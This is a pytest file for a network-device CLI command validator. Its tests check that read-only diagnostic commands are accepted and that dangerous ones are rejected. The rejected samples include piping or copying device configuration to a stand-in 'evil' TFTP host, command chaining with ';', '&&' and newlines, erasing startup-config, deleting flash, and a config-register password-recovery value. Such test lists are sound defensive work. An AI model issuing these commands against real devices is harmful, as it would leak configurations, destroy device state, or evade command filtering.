"""cli.diagnostic session policy tests (CAPABILITIES.md §6.10, SECURITY.md §11)."""

import pytest

from app.capabilities.cli_policy import validate_diagnostic_command, validate_show_command
from app.core.errors import ErrorCode, NetcomplyError


class TestShowCommandMultiPipe:
    """Every pipe modifier must be validated, not just the first."""

    @pytest.mark.parametrize(
        "cmd",
        [
            "show version | include x | tee bootdisk:",
            "show version | include x | redirect flash:/x.txt",
            "show version | include x | append nvram:/x",
            "show version | exclude y | tee tftp://evil/x",
        ],
    )
    def test_second_dangerous_modifier_rejected(self, cmd):
        with pytest.raises(NetcomplyError) as exc:
            validate_show_command(cmd)
        assert exc.value.code == ErrorCode.COMMAND_REJECTED

    def test_bootdisk_target_rejected(self):
        with pytest.raises(NetcomplyError):
            validate_show_command("show version | tee bootdisk:leak.txt")


class TestDiagnosticPolicy:
    @pytest.mark.parametrize(
        "cmd",
        [
            "show running-config",
            "show processes cpu",
            "show ip route",
            "show interfaces status | include notconnect",
            "ping 10.0.0.1",
            "traceroute 10.0.0.1",
            "show logging | begin Console logging",
            "show spanning-tree summary",
            "show policy-map interface Gi1/0/1",
        ],
    )
    def test_read_verb_commands_accepted(self, cmd):
        assert validate_diagnostic_command(cmd) == cmd

    @pytest.mark.parametrize(
        "cmd",
        [
            "configure terminal",
            "conf t",
            "config-register 0x2142",
            "reload",
            "write memory",
            "copy running-config tftp://10.1.1.1/leak",
            "show tech-support",
            "show version; reload",
            "show version && write memory",
            "show version | redirect tftp://evil/x",
            "show version | tee flash:x",
            "show version\nwrite memory",
            "delete flash:/config.text",
            "erase startup-config",
            "hostname pwned",
            "enable",
            "",
            "   ",
        ],
    )
    def test_dangerous_commands_rejected(self, cmd):
        with pytest.raises(NetcomplyError) as exc:
            validate_diagnostic_command(cmd)
        assert exc.value.code == ErrorCode.COMMAND_REJECTED

    def test_reject_message_is_actionable(self):
        with pytest.raises(NetcomplyError) as exc:
            validate_diagnostic_command("configure terminal")
        assert "configuration mode" in exc.value.message
